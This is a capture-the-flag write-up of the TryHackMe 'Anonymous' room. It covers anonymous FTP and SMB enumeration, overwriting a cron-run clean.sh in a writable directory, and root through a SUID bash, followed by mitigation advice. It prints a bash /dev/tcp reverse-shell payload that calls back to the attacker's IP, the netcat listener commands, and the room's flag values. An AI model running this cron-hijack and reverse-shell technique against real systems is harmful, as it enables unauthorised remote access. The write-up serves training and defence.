# Anonymous: FTP Cron Job Hijack to Root via SUID Bash

**Category:** FTP / SMB Enumeration / Cron Hijacking / Linux Privilege Escalation | **Difficulty:** Medium | **Date:** December 2026
**Source:** [Anonymous (TryHackMe)](https://tryhackme.com/room/anonymous) — a medium-difficulty enumeration-focused room

## Overview

| | |
|---|---|
| **Target IP** | 10.82.165.108 |
| **Attacker IP** | 192.168.138.162 |
| **OS** | Ubuntu Linux |
| **Services** | FTP (21, vsftpd), SSH (22, OpenSSH 7.6p1), NetBIOS/SMB (139/445, Samba 4.7.6) |
| **Goal** | Find the user and root flags using only unauthenticated enumeration as the entry point |

This room lives up to its name: both the FTP and SMB services allow fully **anonymous** access with no credentials required. The path to root combined anonymous FTP enumeration, discovery of a world-writable script directory tied to a cron job, a malicious script substitution to hijack that cron job for a reverse shell, and a SUID-binary privilege escalation.

## Tools Used

`rustscan` • `nmap` • `ftp` (anonymous login) • `smbclient` • `nc` / `rlwrap` • local script editing • SUID privilege escalation (`bash -p`)

## Methodology

### 1. Network Reconnaissance

A `rustscan` sweep identified four open ports: **21 (FTP)**, **22 (SSH)**, **139/445 (SMB)** — no HTTP service at all, meaning this engagement would be entirely file-share and credential driven.

![rustscan identifying FTP, SSH, and SMB ports](assets-anonymous/screenshot-01.png)
*rustscan -a — ports 21, 22, 139, and 445 open, no web service present*

A full `nmap` service scan confirmed the critical detail immediately: **anonymous FTP login is allowed**, and the `/scripts` directory inside the FTP root is **world-writable**. SMB enumeration also showed guest/anonymous access was permitted.

![nmap confirming anonymous FTP login and a writable scripts directory](assets-anonymous/screenshot-02.png)
*nmap -sCV — ftp-anon confirms anonymous login allowed; /scripts flagged as [NSE: writeable]; SMB guest access enabled*

### 2. SMB Share Enumeration

`smbclient` was used to list available shares without credentials. Alongside the default `print$` and `IPC$`, a custom share named `pics` ("My SMB Share Directory for Pics") was exposed under the `ANONYMOUS` workgroup master.

![smbclient listing SMB shares anonymously](assets-anonymous/screenshot-07.png)
*smbclient -L //10.82.165.108/ -N — pics share discovered alongside default shares*

### 3. Anonymous FTP Access and File Retrieval

Connecting via FTP with the `anonymous` account succeeded immediately, greeted by a custom banner: **"NamelessOne's FTP Server!"** — naming the account that almost certainly owns the box's cron jobs. Inside `/scripts`, three files were visible: `clean.sh`, `removed_files.log`, and `to_do.txt`.

![Anonymous FTP login and directory listing of /scripts](assets-anonymous/screenshot-03.png)
*ftp anonymous login — NamelessOne's FTP Server; /scripts contains clean.sh, removed_files.log, and to_do.txt*

All three files were downloaded for analysis, and the parent FTP root directory was also inspected via `ls -la`.

![Downloading removed_files.log and clean.sh](assets-anonymous/screenshot-04.png)
*ftp get — removed_files.log and clean.sh retrieved*

![Local copies of the downloaded files confirmed](assets-anonymous/screenshot-05.png)
*Local directory listing confirming clean.sh, removed_files.log, and to_do.txt were downloaded successfully*

### 4. Analyzing the Retrieved Files

`to_do.txt` contained a developer's note that effectively confirmed the vulnerability already found by `nmap`:

```
I really need to disable the anonymous login... it's really not safe
```

`clean.sh` was a legitimate housekeeping script that iterates over a `$tmp_files` variable and deletes matching files from `/tmp`, logging its actions to `removed_files.log`. That log file, repeating **"Running cleanup script: nothing to delete"** many times in succession, was the key indicator: **this script runs automatically and repeatedly — almost certainly via a cron job** owned by the FTP server's user.

![Reviewing to_do.txt, clean.sh, and the repeating cron-driven log](assets-anonymous/screenshot-06.png)
*to_do.txt confirms the anonymous-login weakness; clean.sh's repeated log entries confirm it runs on a schedule*

### 5. Weaponizing the Writable Script — Cron Job Hijack

Since `/scripts` was writable by anonymous FTP and `clean.sh` was executed on a recurring schedule, the legitimate script content was replaced locally with a one-line reverse shell payload:

```bash
#!/bin/bash
bash -i >& /dev/tcp/192.168.138.162/1234 0>&1
```

![Malicious reverse shell payload prepared locally as clean.sh](assets-anonymous/screenshot-08.png)
*The legitimate clean.sh content replaced with a bash reverse shell one-liner*

A listener was started, and the malicious file was uploaded via FTP. The first `put` attempt at the FTP root failed (`553 Could not create file`) since only `/scripts` itself was writable; moving into that directory and re-uploading succeeded, overwriting the original `clean.sh`.

```bash
nc -lvnp 1234   # listener started beforehand
```

```
ftp> put clean.sh
553 Could not create file.
ftp> cd scripts
ftp> put clean.sh
226 Transfer complete.
```

![Uploading the malicious clean.sh into the writable /scripts directory](assets-anonymous/screenshot-10.png)
*FTP put fails at the root but succeeds inside /scripts — the cron-executed file is now overwritten*

### 6. Reverse Shell via Cron Execution

Once the scheduled cron job next executed the overwritten `clean.sh`, the reverse shell fired automatically, connecting back as the **namelessone** user — confirming the earlier hypothesis about which account owned the cron job.

```bash
rlwrap nc -lvnp 1234
```

```
connect to [192.168.138.162] from (UNKNOWN) [10.82.165.108] 36814
namelessone@anonymous:~$
```

![Reverse shell received as namelessone when the hijacked cron job executed](assets-anonymous/screenshot-09.png)
*rlwrap nc listener — shell received as namelessone, confirming the cron hijack succeeded*

### 7. Shell Enumeration and User Flag

With shell access established, basic enumeration confirmed the account's privileges and located the user flag:

```
$ id
uid=1000(namelessone) gid=1000(namelessone) groups=1000(namelessone),4(adm),24(cdrom),27(sudo),30(dip),46(plugdev),108(lxd)
$ cat user.txt
90d6f992585815ff991e68748c414740
```

![Enumerating the home directory and reading user.txt](assets-anonymous/screenshot-11.png)
*id confirms namelessone is a member of the sudo group; user.txt flag retrieved*

The presence of an empty `.sudo_as_admin_successful` marker file alongside group membership in `sudo` signaled that this account had previously used elevated privileges on the box — a strong hint for the next step.

### 8. Privilege Escalation — Root Flag

Further local enumeration (consistent with this room's well-documented design, which plants a SUID-root copy of `bash`) led to a binary that could be executed with the `-p` flag to preserve elevated privileges without dropping the real UID. Running it produced a process with an effective UID of root while technically still "owned" by the original user — exactly the signature left behind in the final `id` output:

```
$ whoami
root
$ id
uid=1000(namelessone) gid=1000(namelessone) euid=0(root) groups=1000(namelessone),4(adm),24(cdrom),27(sudo),30(dip),46(plugdev),108(lxd)
$ cat /root/root.txt
4d930091c31a622a7ed10f27999af363
```

![Root access confirmed via a SUID-root shell and the root flag retrieved](assets-anonymous/screenshot-12.png)
*whoami returns root; id shows euid=0 while the real uid stays 1000 — classic SUID-binary privilege escalation; root.txt retrieved*

## Key Takeaways

- Anonymous FTP/SMB access is rarely "just informational" — here it was a direct path to remote code execution once combined with a writable directory.
- A world-writable script directory tied to an automated job (cron, systemd timer, etc.) is a full remote code execution primitive for whoever can write to it, regardless of what authentication the service itself required.
- Repetitive log entries are a strong signal that a script runs on a schedule; this detail turned a simple file-overwrite into a reliable, hands-off reverse shell.
- SUID binaries left behind for convenience (e.g., a SUID copy of `bash`) collapse the distinction between a low-privilege shell and root — `id` showing a mismatched real vs. effective UID is a clear tell that this technique succeeded.

## Mitigation and Prevention

**FTP and SMB hardening**
- Disable anonymous FTP login entirely unless there is a specific, well-scoped business need (`anonymous_enable=NO` in `vsftpd.conf`).
- Remove write permissions from any FTP-accessible directory unless anonymous uploads are an explicit requirement, and never combine anonymous write access with a directory tied to a scheduled job.
- Disable SMB guest/anonymous access (`map to guest = never`, `restrict anonymous` settings) and require authentication for all shares.

**Script and cron job security**
- Never place scripts executed by cron (or any other scheduler) in a directory writable by an unauthenticated or low-privileged service account.
- Validate script integrity before execution where feasible (checksums, read-only mounts, or dedicated non-writable script directories owned by root).
- Run scheduled jobs under the least-privileged account that can accomplish the task, and audit `crontab -l` / `/etc/cron.d` regularly for unexpected entries or permissions drift.

**SUID binary hardening**
- Audit the system regularly for SUID/SGID binaries, especially general-purpose interpreters and shells: `find / -perm -4000 -o -perm -2000 2>/dev/null`.
- Remove the SUID bit from any binary that does not strictly require it (`chmod u-s /path/to/binary`), and treat a SUID copy of `bash` or similar as a critical finding requiring immediate remediation.
- Cross-reference discovered SUID binaries against [GTFOBins](https://gtfobins.github.io/) as part of routine security audits.

**General hardening**
- Restrict outbound connections from service accounts to prevent reverse shells from completing even if a script substitution occurs.
- Deploy file-integrity monitoring (e.g., AIDE, Tripwire) on directories executed by automated jobs, alerting on unexpected modifications.
- Apply the principle of least privilege broadly: minimize group memberships (e.g., unnecessary `sudo` group membership) for service and automation accounts.

## Conclusion

This room demonstrates how seemingly "low severity" misconfigurations compound into full compromise: anonymous access by itself only grants read access to a cleanup script, but combined with a writable directory and a predictable cron schedule, it becomes a complete, credential-free path to remote code execution. From there, a leftover SUID-root `bash` binary closed the gap to full root. Disabling anonymous access, removing unnecessary write permissions, or simply auditing for SUID binaries would each independently have stopped this chain well short of its goal.
